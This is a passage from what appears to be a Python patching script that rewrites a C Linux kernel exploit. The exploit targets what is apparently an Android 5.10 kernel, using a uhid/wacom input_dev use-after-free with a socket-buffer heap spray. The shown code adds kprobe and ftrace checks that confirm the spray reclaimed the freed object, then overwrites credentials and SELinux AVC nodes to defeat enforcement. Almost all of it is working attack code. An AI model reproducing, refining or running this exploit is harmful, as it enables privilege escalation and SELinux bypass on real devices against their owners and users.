            sleep_ms_exact(1);
            trace_wr(TR_PATH "/tracing_on", "0");
            sleep_ms_exact(1);""",
    ))

    _timing_edits.append((
        "child R guard 1ms",
        r"""            if (ef >= 0) {
                (void)!write(ef, "0", 1);
                close(ef);
                usleep(20000);
            }
            enf = (uint32_t)selinux_enforce_now();""",
        r"""            if (ef >= 0) {
                (void)!write(ef, "0", 1);
                close(ef);
                sleep_ms_exact(1);
            }
            enf = (uint32_t)selinux_enforce_now();""",
    ))

    for _name, _old, _new in _timing_edits:
        if text.count(_old) != 1:
            die("timing edit '%s' anchor count=%d" %
                (_name, text.count(_old)))
        text = text.replace(_old, _new)

    # ---- trace-confirmed reclaim + kprobe-verified AVC node selection ----
    _verify_edits = []

    _verify_edits.append((
        "trace_prepare mandatory kmalloc enable",
        r'''    if (trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
                 "enable_event:kmem:kmem_cache_alloc\n") != 0)
        return -1;
    /* kmem:kmalloc carries the lsm_cred_alloc kzalloc (the SELinux blob)
     * and is optional: without it the cred is still found. */
    trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
             "enable_event:kmem:kmalloc\n");''',
        r'''    if (trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
                 "enable_event:kmem:kmem_cache_alloc\n") != 0)
        return -1;
    /* kmem:kmalloc is mandatory too: it carries the cred/blob records,
     * the touch input_dev allocation, and the spray allocation. */
    if (trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
                 "enable_event:kmem:kmalloc\n") != 0)
        return -1;''',
    ))

    _verify_helpers = r'''#define TRACE_TOUCH_SITE_LOW21 0x1619e0UL
#define TRACE_TOUCH_REQ 0x630ULL
#define TRACE_SPRAY_REQ 2048ULL
/* __alloc_skb passes its own caller (_RET_IP_) as
 * __kmalloc_track_caller's call_site.  The AF_UNIX stream spray reaches it
 * through alloc_skb_with_frags, whose bl __alloc_skb return address is
 * 0xffffffc0092d9730 (low21 0xd9730). */
#define TRACE_SPRAY_SITE_LOW21 0xd9730UL

#define AVC_PROBE_COMM "davcchk"
#define AVC_TARGET_TCLASS 1u
#define AVC_TARGET_REQ 128u
#define AVC_PROBE_MAP_MAX 32

struct avc_probe_ent {
    uint32_t ssid;
    uint32_t tsid;
    uint32_t tclass;
    unsigned long long node;
};

static int trace_nr_cpus(void) {
    long n = sysconf(_SC_NPROCESSORS_CONF);

    if (n < 1)
        return 8;
    if (n > CPU_SETSIZE)
        n = CPU_SETSIZE;
    return (int)n;
}

static int trace_touch_candidates(const unsigned char *b, size_t n,
                                  unsigned long long *out, int max) {
    int nseen = 0;

    if (max <= 0)
        return 0;
    for (size_t base = 0; base + TR_PAGE <= n; base += TR_PAGE) {
        unsigned long long commit = trace_u64(b, base + 8);
        size_t o = base + 16, end = base + 16 + commit;
        if (end > base + TR_PAGE)
            end = base + TR_PAGE;
        while (o + 4 <= end) {
            unsigned hdr = trace_u32(b, o), tl = hdr & 31, td = hdr >> 5;
            size_t total;
            int data = 0;

            if (tl == 29) {
                if (!td || o + 8 > end)
                    break;
                total = 4 + (size_t)trace_u32(b, o + 4);
            } else if (tl == 30 || tl == 31) {
                total = 8;
            } else if (tl == 0) {
                if (o + 8 > end)
                    break;
                total = 4 + (size_t)trace_u32(b, o + 4);
                data = 1;
            } else {
                total = 4 + (size_t)tl * 4;
                data = 1;
            }
            if (total < 4 || total > end - o)
                break;
            size_t p = o + (tl == 0 ? 8 : 4);
            if (data && total >= 28 && p + 41 <= end) {
                unsigned long long site = trace_u64(b, p + 8);
                unsigned long long ptr = trace_u64(b, p + 16);
                unsigned long long req = trace_u64(b, p + 24);

                if ((site & 0x1fffff) == TRACE_TOUCH_SITE_LOW21 &&
                    req == TRACE_TOUCH_REQ && ptr &&
                    (ptr >> 48) == 0xffffULL) {
                    int dup = 0;

                    for (int k = 0; k < nseen; k++)
                        if (out[k] == ptr) {
                            dup = 1;
                            break;
                        }
                    if (!dup && nseen < max)
                        out[nseen++] = ptr;
                }
            }
            if (total < 4)
                break;
            o += total;
        }
    }
    return nseen;
}

static long g_spray_pid_n, g_spray_ptr_n, g_spray_req_n, g_spray_site_n;
static unsigned long long g_spray_bytes;
static unsigned long long g_spray_site_sample;
static unsigned long g_spray_site_low_sample;
static unsigned long long g_spray_ptr_req_sample;
static unsigned long long g_spray_ptr_site_sample;
static unsigned long g_spray_ptr_low_sample;

static int trace_spray_verified(const unsigned char *b, size_t n,
                                int pid, unsigned long long want_ptr) {
    for (size_t base = 0; base + TR_PAGE <= n; base += TR_PAGE) {
        unsigned long long commit = trace_u64(b, base + 8);
        size_t o = base + 16, end = base + 16 + commit;
        if (end > base + TR_PAGE)
            end = base + TR_PAGE;
        while (o + 4 <= end) {
            unsigned hdr = trace_u32(b, o), tl = hdr & 31, td = hdr >> 5;
            size_t total;
            int data = 0;

            if (tl == 29) {
                if (!td || o + 8 > end)
                    break;
                total = 4 + (size_t)trace_u32(b, o + 4);
            } else if (tl == 30 || tl == 31) {
                total = 8;
            } else if (tl == 0) {
                if (o + 8 > end)
                    break;
                total = 4 + (size_t)trace_u32(b, o + 4);
                data = 1;
            } else {
                total = 4 + (size_t)tl * 4;
                data = 1;
            }
            if (total < 4 || total > end - o)
                break;
            size_t p = o + (tl == 0 ? 8 : 4);
            if (data && total >= 28 && p + 41 <= end &&
                (int)trace_u32(b, p + 4) == pid) {
                unsigned long long site = trace_u64(b, p + 8);
                unsigned long long ptr = trace_u64(b, p + 16);
                unsigned long long req = trace_u64(b, p + 24);
                unsigned long low = site & 0x1fffff;

                g_spray_pid_n++;
                if (ptr == want_ptr) {
                    g_spray_ptr_n++;
                    g_spray_ptr_req_sample = req;
                    g_spray_ptr_site_sample = site;
                    g_spray_ptr_low_sample = low;
                    if (req == TRACE_SPRAY_REQ) {
                        g_spray_req_n++;
                        g_spray_site_sample = site;
                        g_spray_site_low_sample = low;
                        if (low == TRACE_SPRAY_SITE_LOW21) {
                            g_spray_site_n++;
                            return 1;
                        }
                    }
                }
            }
            if (total < 4)
                break;
            o += total;
        }
    }
    return 0;
}

static int trace_spray_scan_fd(int fd, unsigned char *tb, size_t cap,
                               int pid, unsigned long long want_ptr) {
    size_t tot = 0;

    while (tot < cap) {
        ssize_t n = read(fd, tb + tot, cap - tot);

        if (n < 0 && errno == EINTR)
            continue;
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK))
            break;
        if (n <= 0)
            break;
        tot += (size_t)n;
    }
    if (tot > 0) {
        g_spray_bytes += (unsigned long long)tot;
        return trace_spray_verified(tb, tot, pid, want_ptr);
    }
    return 0;
}

/* AVC-only variant of spray_spread(): poll and consume the capture CPU's
 * already-open trace_pipe_raw after every chunk so the per-CPU ring cannot
 * wrap and overwrite the reclaim record before it is verified.  Keeping the
 * fd open avoids allocating trace iterator objects while the freed input_dev
 * slot is waiting to be reclaimed.  Timing uses the same absolute chunk
 * schedule as spray_spread(). */
static int avc_spray_spread_verified(int fd, int pid,
                                     unsigned long long want_ptr,
                                     long n, long ms,
                                     const unsigned char *buf,
                                     unsigned char *tb, size_t cap,
                                     int *matched) {
    const long chunk = 384;
    long chunks = (n + chunk - 1) / chunk;
    long long start_us, total_us;

    if (n <= 0)
        return 0;
    if (ms < 1)
        ms = 1;
    start_us = now_us_mono();
    total_us = (long long)ms * 1000LL;
    for (long c = 0; c < chunks; c++) {
        long k = (c == chunks - 1) ? n - chunk * (chunks - 1) : chunk;

        if (c > 0) {
            long long due = start_us + total_us * c / (chunks - 1);

            sleep_until_us(due);
        }
        if (k > 0 && spray_fire(k, buf) < 0)
            return -1;
        if (!*matched &&
            trace_spray_scan_fd(fd, tb, cap, pid, want_ptr))
            *matched = 1;
    }
    return 0;
}

static int avc_trace_write(const char *path, const char *s, int append) {
    int flags = O_WRONLY | O_CLOEXEC | (append ? O_APPEND : O_TRUNC);
    size_t len = strlen(s);
    int fd = open(path, flags);
    ssize_t n;
    int e;

    if (fd < 0)
        return -1;
    n = write(fd, s, len);
    e = errno;
    if (close(fd) != 0 && n == (ssize_t)len) {
        n = -1;
        e = errno;
    }
    errno = e;
    return n == (ssize_t)len ? 0 : -1;
}

static int avc_probe_del(const char *cmd) {
    if (avc_trace_write(TR_PATH "/kprobe_events", cmd, 1) == 0)
        return 0;
    if (errno == ENOENT || errno == EINVAL)
        return 0;
    return -1;
}

static int avc_probes_setup(void) {
    if (avc_probe_del("-:irq/davcins\n") != 0 ||
        avc_probe_del("-:irq/davcnod\n") != 0 ||
        avc_probe_del("-:irq/davcden\n") != 0) {
        fprintf(stderr, "[-] avc: removing stale probes failed errno=%d\n",
                errno);
        goto fail;
    }
    if (avc_trace_write(TR_PATH "/events/irq/enable", "0\n", 0) != 0) {
        fprintf(stderr, "[-] avc: irq event disable failed errno=%d\n",
                errno);
        goto fail;
    }
    if (avc_trace_write(TR_PATH "/kprobe_events",
            "p:irq/davcins avc_insert ssid=$arg2:u32 tsid=$arg3:u32 "
            "tclass=$arg4:u32 comm=$comm:string\n", 1) != 0) {
        fprintf(stderr, "[-] avc: davcins probe write failed errno=%d\n",
                errno);
        goto fail;
    }
    if (avc_trace_write(TR_PATH "/kprobe_events",
            "r:irq/davcnod avc_alloc_node node=$retval:x64 "
            "comm=$comm:string\n", 1) != 0) {
        fprintf(stderr, "[-] avc: davcnod probe write failed errno=%d\n",
                errno);
        goto fail;
    }
    if (avc_trace_write(TR_PATH "/kprobe_events",
            "p:irq/davcden avc_denied ssid=$arg2:u32 tsid=$arg3:u32 "
            "tclass=$arg4:u32 req=$arg5:u32 comm=$comm:string\n", 1) != 0) {
        fprintf(stderr, "[-] avc: davcden probe write failed errno=%d\n",
                errno);
        goto fail;
    }
    if (avc_trace_write(TR_PATH "/events/irq/enable", "1\n", 0) != 0) {
        fprintf(stderr, "[-] avc: irq event enable failed errno=%d\n", errno);
        goto fail;
    }
    {
        int fd = open(TR_PATH "/trace", O_RDONLY | O_CLOEXEC);
        char tmp[256];
        ssize_t n;

        if (fd < 0) {
            fprintf(stderr, "[-] avc: /trace open failed errno=%d\n", errno);
            goto fail;
        }
        n = read(fd, tmp, sizeof(tmp));
        if (n < 0 && errno != EAGAIN && errno != EWOULDBLOCK) {
            fprintf(stderr, "[-] avc: /trace read failed errno=%d\n", errno);
            (void)close(fd);
            goto fail;
        }
        (void)close(fd);
    }
    return 0;
fail:
    (void)avc_trace_write(TR_PATH "/events/irq/enable", "0\n", 0);
    (void)avc_trace_write(TR_PATH "/kprobe_events", "-:irq/davcins\n", 1);
    (void)avc_trace_write(TR_PATH "/kprobe_events", "-:irq/davcnod\n", 1);
    (void)avc_trace_write(TR_PATH "/kprobe_events", "-:irq/davcden\n", 1);
    return -1;
}

static void avc_probes_cleanup(void) {
    (void)avc_trace_write(TR_PATH "/events/irq/enable", "0\n", 0);
    (void)avc_trace_write(TR_PATH "/kprobe_events", "-:irq/davcins\n", 1);
    (void)avc_trace_write(TR_PATH "/kprobe_events", "-:irq/davcnod\n", 1);
    (void)avc_trace_write(TR_PATH "/kprobe_events", "-:irq/davcden\n", 1);
}

static int avc_line_comm(const char *line, char *out, size_t cap) {
    const char *p = strstr(line, "comm=\"");
    const char *q;
    size_t len;

    if (!p || cap == 0)
        return -1;
    p += 6;
    q = strchr(p, '"');
    if (!q)
        return -1;
    len = (size_t)(q - p);
    if (len >= cap)
        len = cap - 1;
    memcpy(out, p, len);
    out[len] = 0;
    return 0;
}

static int avc_line_u64(const char *line, const char *key,
                        unsigned long long *out) {
    const char *p = strstr(line, key);
    char *end = NULL;
    unsigned long long v;

    if (!p)
        return -1;
    p += strlen(key);
    errno = 0;
    v = strtoull(p, &end, 0);
    if (errno != 0 || end == p)
        return -1;
    *out = v;
    return 0;
}

static int avc_text_target_nodes(const char *comm_tag,
                                 unsigned long long *out, int max) {
    char line[1024];
    char comm[32];
    struct avc_probe_ent map[AVC_PROBE_MAP_MAX];
    int nmap = 0, nout = 0;
    int have_pending = 0;
    uint32_t pssid = 0, ptsid = 0, ptclass = 0;
    FILE *f;

    if (max <= 0)
        return 0;
    memset(map, 0, sizeof(map));
    f = fopen(TR_PATH "/trace", "r");
    if (!f)
        return -1;
    while (fgets(line, sizeof(line), f)) {
        unsigned long long a, b, c, v;

        if (avc_line_comm(line, comm, sizeof(comm)) != 0 ||
            strcmp(comm, comm_tag) != 0)
            continue;
        if (strstr(line, "davcins:")) {
            if (avc_line_u64(line, "ssid=", &a) != 0 ||
                avc_line_u64(line, "tsid=", &b) != 0 ||
                avc_line_u64(line, "tclass=", &c) != 0)
                continue;
            have_pending = 1;
            pssid = (uint32_t)a;
            ptsid = (uint32_t)b;
            ptclass = (uint32_t)c;
        } else if (strstr(line, "davcnod:")) {
            if (!have_pending)
                continue;
            if (avc_line_u64(line, "node=", &v) != 0 || !v) {
                have_pending = 0;
                continue;
            }
            if (nmap == AVC_PROBE_MAP_MAX) {
                memmove(map, map + 1,
                        (AVC_PROBE_MAP_MAX - 1) * sizeof(map[0]));
                nmap--;
            }
            map[nmap].ssid = pssid;
            map[nmap].tsid = ptsid;
            map[nmap].tclass = ptclass;
            map[nmap].node = v;
            nmap++;
            have_pending = 0;
        } else if (strstr(line, "davcden:")) {
            if (avc_line_u64(line, "ssid=", &a) != 0 ||
                avc_line_u64(line, "tsid=", &b) != 0 ||
                avc_line_u64(line, "tclass=", &c) != 0 ||
                avc_line_u64(line, "req=", &v) != 0)
                continue;
            if ((uint32_t)c != AVC_TARGET_TCLASS ||
                (uint32_t)v != AVC_TARGET_REQ)
                continue;
            for (int i = nmap - 1; i >= 0; i--) {
                if (map[i].ssid == (uint32_t)a &&
                    map[i].tsid == (uint32_t)b &&
                    map[i].tclass == (uint32_t)c) {
                    unsigned long long node = map[i].node;
                    int dup = 0;

                    for (int k = 0; k < nout; k++)
                        if (out[k] == node) {
                            dup = 1;
                            break;
                        }
                    if (!dup && nout < max)
                        out[nout++] = node;
                    break;
                }
            }
        }
    }
    if (ferror(f)) {
        (void)fclose(f);
        return -1;
    }
    if (fclose(f) != 0)
        return -1;
    return nout;
}

static int avc_filter_raw_nodes(const unsigned long long *raw, int nraw,
                                const unsigned long long *verified, int nver,
                                unsigned long long *out, int max) {
    int nout = 0;

    if (max <= 0)
        return 0;
    for (int i = 0; i < nraw; i++) {
        int ok = 0, dup = 0;

        if (!raw[i])
            continue;
        for (int j = 0; j < nver; j++)
            if (raw[i] == verified[j]) {
                ok = 1;
                break;
            }
        if (!ok)
            continue;
        for (int k = 0; k < nout; k++)
            if (out[k] == raw[i]) {
                dup = 1;
                break;
            }
        if (!dup && nout < max)
            out[nout++] = raw[i];
    }
    return nout;
}

'''

    _verify_edits.append((
        "insert trace/AVC verification helpers",
        'static int direct_uaf_write_ex(unsigned long long target, long spray_n,\n'
        '                               long spread_ms, int syn_zero) {',
        _verify_helpers +
        'static int direct_uaf_write_ex(unsigned long long target, long spray_n,\n'
        '                               long spread_ms, int syn_zero) {',
    ))

    for _name, _old, _new in _verify_edits:
        if text.count(_old) != 1:
            die("verify edit '%s' anchor count=%d" %
                (_name, text.count(_old)))
        text = text.replace(_old, _new)

    # AVC-stage trace-confirmed UAF reclaim.  The first credential and
    # capability stage keeps the baseline direct_uaf_write_ex() unchanged;
    # only the AVC stage (fsuid + node writes/invalidations) uses this
    # verified variant.  Each wacom HID device allocates three input_devs at
    # the same kmalloc site/size: pen, touch, pad (wacom_parse_and_register
    # stores them at +0x330/+0x338/+0x340 and copies +0x338 to
    # shared->touch_input).  The pad device is created outside the capture
    # window, the touch window must show exactly the three ordered
    # allocations on one CPU, and the second one is the touch_input freed by
    # uhid_destroy(fd_t).  After spray, a second trace window must prove a
    # 2048-byte spray allocation landed on that exact pointer in this PID on
    # the capture CPU before the pad MUTE report is allowed to fire.
    _du_anchor = (
        "static int direct_uaf_write_syn(unsigned long long target, long spray_n,\n"
        "                                long spread_ms) {\n"
        "    return direct_uaf_write_ex(target, spray_n, spread_ms, 1);\n"
        "}\n"
    )
    if text.count(_du_anchor) != 1:
        die("direct_uaf_write_syn anchor count=%d" % text.count(_du_anchor))
    _du_new = r'''static int avc_direct_uaf_write_verified_ex(unsigned long long target,
                                               long spray_n, long spread_ms,
                                               int syn_zero) {
    unsigned char *spray_buf = malloc(SPRAY_LEN);
    unsigned char *tb = NULL;
    int fd_t = -1, fd_p = -1;
    int rc = -1;
    cpu_set_t saved_aff;
    int pinned = 0, trace_active = 0, trace_fd = -1;
    unsigned long long touch_ptr = 0;
    unsigned long long touch_cands[3];
    int touch_cpu = -1, touch_count = 0, touch_ambig = 0;

    if (!spray_buf)
        return -1;
    tb = malloc(TRACE_BUF_BYTES);
    if (!tb)
        goto out;
    fd_t = uhid_open();
    fd_p = uhid_open();
    if (fd_t < 0 || fd_p < 0)
        goto out;
    /* Create and start the pad outside the touch capture window: both
     * devices allocate an input_dev through the same call site and size,
     * so the pad would otherwise compete with the touch candidate. */
    if (uhid_create(fd_p, NAME_PAD, PHYS_COMMON, 0x1102, rdesc_pad,
                    sizeof(rdesc_pad)) < 0)
        goto out;
    if (!pump_until_start(fd_p, now_ms() + 1500)) {
        fprintf(stderr, "[-] direct_uaf: pad did not start\n");
        goto out;
    }
    /* Capture the touch device's input_dev allocations from kmem:kmalloc on
     * all CPUs.  No PID filter: uhid_device_add_worker runs asynchronously
     * in a worker.  wacom_parse_and_register calls
     * devm_input_allocate_device three times unconditionally in order
     * pen, touch, pad, all with the same input_allocate_device kmalloc
     * call site low21 0x1619e0 and bytes_req 0x630.  Require exactly those
     * three ordered unique canonical candidates on one CPU; anything else
     * (missing, extra noise, split across CPUs) fails closed. */
    if (trace_wr(TR_PATH "/tracing_on", "0") != 0) {
        fprintf(stderr, "[-] direct_uaf: trace off failed\n");
        goto out;
    }
    trace_reset();
    sleep_ms_exact(1);
    if (trace_wr(TR_PATH "/tracing_on", "1") != 0) {
        fprintf(stderr, "[-] direct_uaf: touch trace on failed\n");
        goto out;
    }
    trace_active = 1;
    sleep_ms_exact(1);
    if (uhid_create(fd_t, NAME_TOUCH, PHYS_COMMON, 0x1101, rdesc_touch,
                    sizeof(rdesc_touch)) < 0)
        goto out;
    if (!pump_until_start(fd_t, now_ms() + 1500)) {
        fprintf(stderr, "[-] direct_uaf: touch did not start\n");
        goto out;
    }
    sleep_ms_exact(1);
    if (trace_wr(TR_PATH "/tracing_on", "0") != 0) {
        fprintf(stderr, "[-] direct_uaf: touch trace off failed\n");
        goto out;
    }
    trace_active = 0;
    sleep_ms_exact(1);
    memset(touch_cands, 0, sizeof(touch_cands));
    for (int c = 0; c < trace_nr_cpus(); c++) {
        long tn = trace_read_cpu(c, tb, TRACE_BUF_BYTES);
        unsigned long long found[8];
        int fn;

        if (tn <= 0)
            continue;
        fn = trace_touch_candidates(tb, (size_t)tn, found, 8);
        if (fn <= 0)
            continue;
        if (touch_cpu >= 0 && touch_cpu != c) {
            touch_ambig = 1;
            break;
        }
        touch_cpu = c;
        for (int k = 0; k < fn; k++) {
            if (touch_count >= 3) {
                touch_ambig = 1;
                break;
            }
            touch_cands[touch_count++] = found[k];
        }
        if (touch_ambig)
            break;
    }
    if (touch_ambig || touch_cpu < 0 || touch_count != 3) {
        fprintf(stderr,
                "[-] direct_uaf: touch input_dev candidates=%d%s "
                "(expected 3 ordered wacom input_devs)\n",
                touch_count, touch_ambig ? " (ambiguous)" : "");
        goto out;
    }
    touch_ptr = touch_cands[1];
    printf("[*] direct_uaf: touch input_dev=%#llx cpu=%d candidates=3\n",
           touch_ptr, touch_cpu);
    build_direct_uaf(spray_buf, SPRAY_LEN, target, syn_zero);
    if (sched_getaffinity(0, sizeof(saved_aff), &saved_aff) < 0) {
        perror("sched_getaffinity");
        goto out;
    }
    /* Second trace window: start it before the free so no tracefs setup
     * window sits between uhid_destroy() and the spray.  Each spray chunk
     * is drained while tracing is live: the 1410 KB per-CPU ring would
     * otherwise wrap during a 16384-write run and overwrite the reclaim
     * record. */
    trace_reset();
    sleep_ms_exact(1);
    {
        char path[128];

        snprintf(path, sizeof(path),
                 TR_PATH "/per_cpu/cpu%d/trace_pipe_raw", touch_cpu);
        trace_fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
        if (trace_fd < 0) {
            fprintf(stderr, "[-] direct_uaf: spray trace open failed "
                    "errno=%d\n", errno);
            goto out;
        }
    }
    if (trace_wr(TR_PATH "/tracing_on", "1") != 0) {
        fprintf(stderr, "[-] direct_uaf: spray trace on failed\n");
        goto out;
    }
    trace_active = 1;
    sleep_ms_exact(1);
    /* Drain previous skbs and free the target on the verified allocation
     * CPU, then restore the caller's mask before spraying. */
    pinned = 1;
    if (pin_cpu_exact(touch_cpu, "uaf") != 0) {
        fprintf(stderr, "[-] direct_uaf: cannot pin capture cpu%d\n",
                touch_cpu);
        goto out;
    }
    spray_drain();
    uhid_destroy(fd_t);
    if (sched_setaffinity(0, sizeof(saved_aff), &saved_aff) != 0) {
        perror("sched_setaffinity");
        goto out;
    }
    pinned = 0;
    {
        int matched = 0;

        g_spray_pid_n = g_spray_ptr_n = g_spray_req_n = g_spray_site_n = 0;
        g_spray_bytes = 0;
        g_spray_site_sample = 0;
        g_spray_site_low_sample = 0;
        g_spray_ptr_req_sample = 0;
        g_spray_ptr_site_sample = 0;
        g_spray_ptr_low_sample = 0;
        if (avc_spray_spread_verified(trace_fd, (int)getpid(), touch_ptr,
                                      spray_n, spread_ms, spray_buf,
                                      tb, TRACE_BUF_BYTES, &matched) < 0)
            goto out;
        sleep_ms_exact(1);
        if (trace_wr(TR_PATH "/tracing_on", "0") != 0) {
            fprintf(stderr, "[-] direct_uaf: spray trace off failed\n");
            goto out;
        }
        trace_active = 0;
        sleep_ms_exact(1);
        if (!matched &&
            trace_spray_scan_fd(trace_fd, tb, TRACE_BUF_BYTES,
                                (int)getpid(), touch_ptr))
            matched = 1;
        if (!matched) {
            fprintf(stderr,
                    "[-] direct_uaf: reclaim unverified ptr=%#llx cpu=%d "
                    "bytes=%llu pidn=%ld ptrn=%ld preq=%llu psite=%#llx "
                    "plow=%#lx reqn=%ld siten=%ld site=%#llx low=%#lx\n",
                    touch_ptr, touch_cpu, g_spray_bytes,
                    g_spray_pid_n, g_spray_ptr_n, g_spray_ptr_req_sample,
                    g_spray_ptr_site_sample, g_spray_ptr_low_sample,
                    g_spray_req_n, g_spray_site_n, g_spray_site_sample,
                    g_spray_site_low_sample);
            goto out;
        }
    }
    {
        unsigned char rep[2] = { 0x02, 0x02 }; /* MUTE_DEVICE=1 */

        if (uhid_input_raw(fd_p, rep, sizeof(rep)) < 0)
            goto out;
        g_uaf_trigger_ts_ms = now_ms();
    }
    /* garnet 5.10.246 uhid_char_write calls hid_input_report()
     * synchronously (vmlinux disassembly), so the vals[] store has landed
     * before write() returns.  Keep one short sesame-style guard instead
     * of the old fixed 150 ms sleep before teardown. */
    sleep_ms_exact(UAF_TRIGGER_GUARD_MS);
    rc = 0;
out:
    if (trace_active)
        (void)trace_wr(TR_PATH "/tracing_on", "0");
    if (trace_fd >= 0)
        close(trace_fd);
    if (pinned)
        (void)sched_setaffinity(0, sizeof(saved_aff), &saved_aff);
    if (fd_p >= 0) {
        uhid_destroy(fd_p);
        close(fd_p);
    }
    if (fd_t >= 0) {
        uhid_destroy(fd_t);
        close(fd_t);
    }
    free(tb);
    free(spray_buf);
    return rc;
}

static int avc_direct_uaf_write(unsigned long long target, long spray_n,
                                long spread_ms) {
    return avc_direct_uaf_write_verified_ex(target, spray_n, spread_ms, 0);
}

/* SYN zero word (fsuid/fsgid or AVC candidate key invalidation). */
static int avc_direct_uaf_write_syn(unsigned long long target, long spray_n,
                                    long spread_ms) {
    return avc_direct_uaf_write_verified_ex(target, spray_n, spread_ms, 1);
}

'''
    text = text.replace(_du_anchor, _du_anchor + "\n" + _du_new)

    # Child B: install kprobes, correlate avc_insert/avc_alloc_node with the
    # target avc_denied decision (tclass=1, requested=128), and report only
    # raw kmem candidates that match the verified target node.
    _b_decl_old = (
        "            int open_ok = 0, oerr = 0;\n"
        "            int efd = -1;\n"
        "            unsigned fsu = child_fsuid();\n"
        "            int pre_enf = selinux_enforce_now();\n"
        "            int post_enf = -1;\n"
        "\n"
        "            memset(cand, 0, sizeof(cand));\n"
    )
    _b_decl_new = (
        "            int open_ok = 0, oerr = 0;\n"
        "            int efd = -1;\n"
        "            unsigned fsu = child_fsuid();\n"
        "            int pre_enf = selinux_enforce_now();\n"
        "            int post_enf = -1;\n"
        "            int probe_ok = 0, probes_ready = 0, trace_active = 0;\n"
        "            int nv = -1;\n"
        "            unsigned long long vnode[AVC_MAX_CAND];\n"
        "\n"
        "            memset(cand, 0, sizeof(cand));\n"
        "            memset(vnode, 0, sizeof(vnode));\n"
    )
    if text.count(_b_decl_old) != 1:
        die("child B declarations anchor count=%d" %
            text.count(_b_decl_old))
    text = text.replace(_b_decl_old, _b_decl_new)

    _b_win_start = text.index("            open_ok = 1;\n")
    _b_win_end = text.index("b_report:\n", _b_win_start) + len("b_report:\n")
    _b_win_new = r'''            open_ok = 1;
            if (prctl(PR_SET_NAME, AVC_PROBE_COMM, 0, 0, 0) != 0) {
                fprintf(stderr, "[-] avc: prctl comm failed errno=%d\n",
                        errno);
                goto b_report;
            }
            if (avc_probes_setup() != 0) {
                fprintf(stderr, "[-] avc: kprobe setup failed\n");
                goto b_report;
            }
            probes_ready = 1;
            trace_reset();
            sleep_ms_exact(1);
            if (trace_wr(TR_PATH "/tracing_on", "1") != 0) {
                fprintf(stderr, "[-] avc: tracing_on enable failed\n");
                goto b_report;
            }
            trace_active = 1;
            sleep_ms_exact(1);
            (void)!write(efd, "0", 1);
            close(efd);
            efd = -1;
            /* Tracing writes are synchronous on this kernel; use one
             * short sesame-style guard between write/off/read. */
            sleep_ms_exact(1);
            if (trace_wr(TR_PATH "/tracing_on", "0") != 0) {
                fprintf(stderr, "[-] avc: tracing_on disable failed\n");
                goto b_report;
            }
            trace_active = 0;
            sleep_ms_exact(1);
            post_enf = selinux_enforce_now();
            /* Read the text trace before trace_pipe_raw consumes the rings. */
            nv = avc_text_target_nodes(AVC_PROBE_COMM, vnode,
                                       AVC_MAX_CAND);
            if (nv < 0) {
                fprintf(stderr, "[-] avc: /trace text read failed\n");
                goto b_report;
            }
            tb = malloc(TRACE_BUF_BYTES);
            if (!tb) {
                fprintf(stderr, "[-] avc: trace buffer alloc failed\n");
                goto b_report;
            }
            {
                long tn = trace_read_cpu(cpu, tb, TRACE_BUF_BYTES);

                if (tn <= 0) {
                    fprintf(stderr, "[-] avc: raw trace read failed\n");
                } else if (post_enf == 1) {
                    unsigned long long raw[AVC_MAX_CAND];
                    int nr = trace_avc_ptrs(tb, (size_t)tn, (int)getpid(),
                                            raw, AVC_MAX_CAND);

                    ncand = avc_filter_raw_nodes(raw, nr, vnode, nv,
                                                 cand, AVC_MAX_CAND);
                    probe_ok = 1;
                } else {
                    probe_ok = 1;
                }
            }
            free(tb);
            tb = NULL;
b_report:
            if (trace_active) {
                (void)trace_wr(TR_PATH "/tracing_on", "0");
                trace_active = 0;
            }
            if (probes_ready) {
                avc_probes_cleanup();
                probes_ready = 0;
            }
            if (efd >= 0) {
                close(efd);
                efd = -1;
            }
'''
    text = text[: _b_win_start] + _b_win_new + text[_b_win_end:]

    _b_print_old = (
        "            printf(\"[child] avc trigger pre=%d open=%d errno=%d fsuid=%u \"\n"
        "                   \"post=%d candidates=%d\", pre_enf, open_ok, oerr, fsu,\n"
        "                   post_enf, ncand);\n"
    )
    _b_print_new = (
        "            printf(\"[child] avc trigger pre=%d open=%d errno=%d fsuid=%u \"\n"
        "                   \"post=%d probe=%d candidates=%d\", pre_enf, open_ok,\n"
        "                   oerr, fsu, post_enf, probe_ok, ncand);\n"
    )
    if text.count(_b_print_old) != 1:
        die("child B print anchor count=%d" % text.count(_b_print_old))
    text = text.replace(_b_print_old, _b_print_new)

    _b_struct_old = (
        "                struct {\n"
        "                    uint64_t cand[8];\n"
        "                    uint32_t ncand;\n"
        "                    uint32_t open_ok;\n"
        "                    uint32_t oerr;\n"
        "                    uint32_t fsuid;\n"
        "                    uint32_t pre_enf;\n"
        "                    uint32_t post_enf;\n"
        "                } rb;\n"
    )
    _b_struct_new = (
        "                struct {\n"
        "                    uint64_t cand[8];\n"
        "                    uint32_t ncand;\n"
        "                    uint32_t open_ok;\n"
        "                    uint32_t oerr;\n"
        "                    uint32_t fsuid;\n"
        "                    uint32_t pre_enf;\n"
        "                    uint32_t post_enf;\n"
        "                    uint32_t probe_ok;\n"
        "                } rb;\n"
    )
    if text.count(_b_struct_old) != 1:
        die("child B report struct anchor count=%d" %
            text.count(_b_struct_old))
    text = text.replace(_b_struct_old, _b_struct_new)

    _b_assign_old = (
        "                rb.pre_enf = (uint32_t)pre_enf;\n"
        "                rb.post_enf = (uint32_t)post_enf;\n"
        "                (void)!write(4, &rb, sizeof(rb));\n"
    )
    _b_assign_new = (
        "                rb.pre_enf = (uint32_t)pre_enf;\n"
        "                rb.post_enf = (uint32_t)post_enf;\n"
        "                rb.probe_ok = (uint32_t)probe_ok;\n"
        "                (void)!write(4, &rb, sizeof(rb));\n"
    )
    if text.count(_b_assign_old) != 1:
        die("child B report assign anchor count=%d" %
            text.count(_b_assign_old))
    text = text.replace(_b_assign_old, _b_assign_new)

    # Parent AVC loop: carry probe_ok, keep strict pre=1/post=1, and fail
    # closed without any node write when verification/setup failed.
    _p_struct_old = (
        "        struct {\n"
        "            uint64_t cand[8];\n"
        "            uint32_t ncand;\n"
        "            uint32_t open_ok;\n"
        "            uint32_t oerr;\n"
        "            uint32_t fsuid;\n"
        "            uint32_t pre_enf;\n"
        "            uint32_t post_enf;\n"
        "        } rb;\n"
    )
    _p_struct_new = (
